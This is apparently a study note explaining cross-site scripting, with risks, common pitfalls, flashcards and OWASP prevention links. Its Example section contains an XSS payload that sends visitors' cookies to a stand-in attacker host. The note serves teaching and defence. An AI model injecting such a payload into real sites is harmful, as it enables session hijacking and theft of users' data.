---
title: "Cross-site scripting (XSS)"
aliases: ["Cross-site scripting (XSS)", "XSS"]
tags: ["backend/security", "type/concept", "topic/security"]
category: "Backend, APIs & Servers"
sub-category: "Security"
status: new
level: intermediate
---

# Cross-site scripting

> [!abstract] In a nutshell
> An attack that injects malicious scripts into a web page so they run in other users' browsers.

## What it is
Cross-site scripting, or XSS, is an attack where a hacker sneaks their own JavaScript onto a trusted website so that it runs inside other visitors' browsers. Because the script runs as part of a site the victim trusts, it can do things like steal login cookies, capture what they type, or impersonate them, all without the victim noticing.

The vulnerability appears whenever a site takes input from a user and displays it back on the page without cleaning it first. If a comment box accepts `<script>...</script>` and the site shows that comment to everyone exactly as typed, the script runs for every reader. The fix is to escape or sanitize anything shown on the page so that user content is treated as text to display, not as code to execute.

Think of a community bulletin board where anyone can pin a note. Normally notes are just messages to read. But if someone pins a note that secretly contains instructions, and every passerby follows them automatically, the attacker has hijacked everyone who walked by. XSS turns trusted web pages into that booby-trapped bulletin board.

> [!tip] Why it matters
> - **It targets your users, not just your server** — the attacker's code runs in visitors' browsers.
> - **It can steal sessions** — grabbing cookies lets an attacker log in as the victim.
> - **It's extremely common** — a staple of the OWASP Top 10 for web vulnerabilities.
> - **It can defeat other defenses** — XSS can bypass protections like [[CSRF]] tokens.

## Example
A vulnerable comment field that renders raw input lets an attacker post:

```html
<!-- Attacker types this as a "comment" -->
<script>fetch('https://evil.com/steal?c=' + document.cookie)</script>
```

If the site displays comments without escaping, this script runs for every visitor and sends their cookies to the attacker. The fix: escape `<` and `>` so it shows as harmless text.

## Diagram
```mermaid
flowchart LR
    A[Attacker posts script] --> B[Site stores it unescaped]
    B --> C[Victim loads the page]
    C --> D[Script runs in victim browser]
    D --> E[Cookies or data sent to attacker]
```

> [!warning] Common pitfalls
> - Rendering user input as HTML without escaping it first; this is the core mistake.
> - Forgetting that XSS comes in flavors: stored (saved on the server), reflected (bounced back in a response), and DOM-based (built in the browser).
> - Trusting input that "looks safe," like a name or URL, which can still hide a payload.
> - Using `innerHTML` or similar to inject untrusted content directly into the page.

## Review
What does an XSS attack do?::Injects malicious scripts into a trusted page so they run in other users' browsers. #flashcard
What is the main defense against XSS?::Escaping or sanitizing user input before it's rendered on the page. #flashcard
Name the three main types of XSS.::Stored, reflected, and DOM-based. #flashcard

## Related concepts
- [[SQL injection]] — a sibling injection attack, but aimed at the database instead of the browser.
- [[CSRF]] — a related browser-based attack that XSS can be used to defeat.
- Input validation — cleaning user input as a defensive layer.
- [[HTTP]] — cookies and headers XSS often tries to steal.
- [[Authentication]] — sessions XSS can hijack via stolen cookies.

> [!info]- Learn more
> - [Cross Site Scripting Prevention Cheat Sheet (OWASP)](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
> - [Types of XSS (OWASP Foundation)](https://owasp.org/www-community/Types_of_Cross-Site_Scripting)

---
*Part of [[Backend & APIs (MOC)|Backend & APIs]]*
